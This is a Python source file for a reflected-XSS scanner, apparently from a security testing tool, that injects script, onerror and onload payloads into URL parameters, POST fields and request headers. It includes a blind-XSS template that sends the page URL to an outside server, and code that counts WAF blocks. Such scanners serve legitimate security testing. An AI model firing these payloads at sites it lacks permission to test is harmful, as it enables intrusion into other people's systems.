"""
Pure Python XSS scanner — no dalfox needed.
Tests reflection, DOM patterns, and header injection.
"""
import os
import re
import time
import uuid as _uuid
from html.parser import HTMLParser
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import requests

from ._throttle import (
    BUTTON_FIELDS,
    browser_headers,
    capture_evidence,
    get_scanner_deadline,
    throttle,
    ua,
)
from .payload_tester import load_payloads

requests.packages.urllib3.disable_warnings()

MARKER = "xss" + _uuid.uuid4().hex[:8]

REFLECT_PAYLOADS = [
    f'"><script>alert("{MARKER}")</script>',
    f"'><script>alert('{MARKER}')</script>",
    f'"><img src=x onerror=alert("{MARKER}")>',
    f"<svg/onload=alert('{MARKER}')>",
    f'javascript:alert("{MARKER}")',
    f'"><details open ontoggle=alert("{MARKER}")>',
    f'">{MARKER}<script>',
]

BLIND_PAYLOAD_TEMPLATE = (
    '"><img src=x onerror="new Image().src=\'https://{server}/?p={param}&u=\'+encodeURIComponent(location.href)">'
)

_WAF_STATUS = {403, 406, 429, 501}
_WAF_BODY = ("access denied", "request blocked", "web application firewall", "attention required",
             "mod_security", "incapsula", "request rejected", "forbidden by")


def scan(url: str, post_data: dict = None, cookies: str = None,
         headers: dict = None, blind_server: str = None,
         output_callback=None) -> list[dict]:
    """
    Scan URL GET parameters and optional POST form fields for reflected XSS.
    Returns list of confirmed XSS points.
    """
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    if not params and not post_data:
        return [{"info": "No URL parameters found. Add ?param=value to the URL."}]

    payloads = REFLECT_PAYLOADS + load_payloads("xss")
    findings = []
    hdrs = browser_headers()
    if headers:
        hdrs.update(headers)
    if not cookies:
        cookies = os.environ.get("AMISAFE_COOKIE")
    if cookies:
        hdrs["Cookie"] = cookies

    waf_blocked = 0

    session = requests.Session()
    _deadline = time.time() + get_scanner_deadline()

    _remaining = list(params)
    for param in params:
        if time.time() > _deadline:
            break
        _param_deadline = time.time() + (_deadline - time.time()) / len(_remaining)
        _remaining.pop(0)

        _pre_params = dict(params)
        _pre_params[param] = [MARKER]
        _pre_q = urlencode(_pre_params, doseq=True)
        try:
            _pre_resp = session.get(urlunparse(parsed._replace(query=_pre_q)),
                                    headers=hdrs, timeout=2, verify=False)
            if MARKER not in _pre_resp.text:
                continue
            if not _html_like(_pre_resp.headers.get("Content-Type", "")) and \
                    "json" not in _pre_resp.headers.get("Content-Type", "").lower():
                continue
        except Exception:
            pass

        if output_callback:
            output_callback(f"  Testing XSS on parameter: {param}")

        param_payloads = payloads
        if blind_server:
            param_payloads = [BLIND_PAYLOAD_TEMPLATE.format(server=blind_server, param=param)] + payloads
        for payload in param_payloads:
            if time.time() > _param_deadline:
                break
            test_params = dict(params)
            test_params[param] = [payload]
            test_query = urlencode(test_params, doseq=True)
            test_url   = urlunparse(parsed._replace(query=test_query))

            try:
                hdrs["User-Agent"] = ua()
                resp = session.get(test_url, headers=hdrs, timeout=2, verify=False)
            except Exception:
                continue

            ct = resp.headers.get("Content-Type", "")
            if resp.status_code in _WAF_STATUS or any(w in resp.text[:2000].lower() for w in _WAF_BODY):
                waf_blocked += 1
                continue
            reflected, context = _check_reflection(resp.text, payload)
            if reflected and _html_like(ct):
                findings.append({
                    "type":    "reflected XSS",
                    "param":   param,
                    "payload": payload,
                    "url":     test_url,
                    "context": context,
                    "status":  resp.status_code,
                    "severity": "HIGH",
                    **capture_evidence(resp),
                })
                break

            if "application/json" in ct and MARKER in payload and MARKER in resp.text:
                findings.append({
                    "type":    "reflected XSS in JSON response (verify in browser)",
                    "param":   param,
                    "payload": payload,
                    "url":     test_url,
                    "severity": "MEDIUM",
                })

            throttle()

    if post_data:
        session2 = requests.Session()
        _btn_names = BUTTON_FIELDS | {"btnsign"}
        def _is_button(name: str) -> bool:
            n = name.lower()
            return n in _btn_names or n.startswith("btn") or n.startswith("submit")

        for param in [k for k in post_data if not _is_button(k)]:
            if output_callback:
                output_callback(f"  Testing XSS on POST param: {param}")
            for payload in payloads:
                if time.time() > _deadline:
                    break
                data = {**post_data, param: payload}
                try:
                    hdrs["User-Agent"] = ua()
                    resp = session2.post(url, data=data, headers=hdrs, timeout=10, verify=False)
                    throttle()
                except Exception:
                    continue
                ct = resp.headers.get("Content-Type", "")
                reflected, context = _check_reflection(resp.text, payload)
                if reflected:
                    vtype = "reflected XSS [POST]"
                    if "application/json" in ct:
                        vtype = "reflected XSS in JSON response [POST — verify in browser]"
                    findings.append({
                        "type": vtype, "param": param, "payload": payload,
                        "url": url, "context": context, "severity": "HIGH",
                        **capture_evidence(resp),
                    })
                    break

    findings.extend(_test_header_xss(url, hdrs, session, output_callback))

    findings = _dedupe(findings)
    if waf_blocked and not findings:
        return [{"info": f"{waf_blocked} XSS probe(s) were blocked (403/406/429 or block page) "
                         "while the plain marker was reflected. A WAF is likely filtering payloads, "
                         "so a clean result here is not a pass."}]
    return findings


_INERT_TAGS = {"textarea", "title", "xmp", "noscript", "iframe", "style"}


class _SinkParser(HTMLParser):
    """Finds script elements and on* handlers that overlap the reflected payload."""

    def __init__(self, spans: list[tuple[int, int]], line_starts: list[int], created_tag: bool = False):
        super().__init__(convert_charrefs=False)
        self.created_tag = created_tag
        self.spans = spans
        self.line_starts = line_starts
        self.inert = 0
        self.hit = ""
        self._script_overlaps = False

    def _overlaps(self, tag_text: str) -> bool:
        line, col = self.getpos()
        start = self.line_starts[line - 1] + col
        end = start + len(tag_text or "")
        return any(start <= s_end and end >= s_start for s_start, s_end in self.spans)

    def handle_starttag(self, tag, attrs):
        if tag in _INERT_TAGS:
            self.inert += 1
            return
        if self.inert or self.hit:
            return
        text = self.get_starttag_text() or ""
        overlaps = self._overlaps(text)
        if self.created_tag:
            line, col = self.getpos()
            start = self.line_starts[line - 1] + col
            if any(s_start <= start <= s_end for s_start, s_end in self.spans):
                self.hit = f"payload created a <{tag}> element"
            return
        if tag == "script":
            self._script_overlaps = overlaps
            return
        if not overlaps:
            return
        for name, value in attrs:
            value = value or ""
            if MARKER in value and (name.startswith("on") or value.lower().startswith("javascript:")):
                self.hit = f"executable attribute <{tag} {name}>"

    def handle_endtag(self, tag):
        if tag in _INERT_TAGS and self.inert:
            self.inert -= 1
        if tag == "script":
            self._script_overlaps = False

    def handle_data(self, data):
        if self._script_overlaps and not self.inert and not self.hit and MARKER in data:
            self.hit = "injected <script> element"


def _confirm_in_dom(html: str, payload: str, created_tag: bool = False) -> str:
    """Return a description if the payload produced executable markup, else ''."""
    spans, pos = [], 0
    while (idx := html.find(payload, pos)) != -1:
        spans.append((idx, idx + len(payload)))
        pos = idx + 1
    line_starts = [0]
    for m in re.finditer(r"\n", html):
        line_starts.append(m.end())
    parser = _SinkParser(spans, line_starts, created_tag)
    try:
        parser.feed(html)
        parser.close()
    except Exception:
        return ""
    return parser.hit


def _html_like(content_type: str) -> bool:
    ct = content_type.lower()
    if not ct:
        return True
    return any(t in ct for t in ("html", "xml", "svg"))


def _check_reflection(html: str, payload: str) -> tuple[bool, str]:
    """True only when the payload is reflected raw and parses into executable DOM."""
    from urllib.parse import quote as _q
    url_encoded = _q(payload, safe="")
    if url_encoded in html and payload not in html:
        return False, ""

    _stripped = re.sub(r'<script[^>]*>.*?</script>', '<script></script>',
                       html, flags=re.DOTALL | re.IGNORECASE)

    if payload in _stripped:
        if MARKER in payload:
            hit = _confirm_in_dom(_stripped, payload)
        elif "<" in payload:
            hit = _confirm_in_dom(_stripped, payload, created_tag=True)
        else:
            return False, ""
        return (True, hit) if hit else (False, "")

    if payload in html:
        return False, ""

    if "<" in payload:
        encoded = payload.replace("<", "&lt;").replace(">", "&gt;")
        if encoded in _stripped:
            return False, ""

    return False, ""


def _test_header_xss(url: str, base_hdrs: dict, session: requests.Session,
                      output_callback) -> list[dict]:
    """Test XSS via User-Agent, Referer, X-Forwarded-For headers."""
    findings = []
    test_headers = ["User-Agent", "Referer", "X-Forwarded-For"]
    test_payload = f'"><script>alert("{MARKER}")</script>'

    for hdr in test_headers:
        hdrs = dict(base_hdrs)
        hdrs[hdr] = test_payload
        try:
            resp = session.get(url, headers=hdrs, timeout=8, verify=False)
            if test_payload in resp.text:
                findings.append({
                    "type":    "header-based XSS",
                    "header":  hdr,
                    "payload": test_payload,
                    "url":     url,
                    "severity": "HIGH",
                    **capture_evidence(resp),
                })
        except Exception:
            pass
        throttle()

    return findings


def _dedupe(findings: list[dict]) -> list[dict]:
    seen = set()
    result = []
    for f in findings:
        key = (f.get("param", ""), f.get("payload", "")[:30], f.get("type", ""))
        if key not in seen:
            seen.add(key)
            result.append(f)
    return result
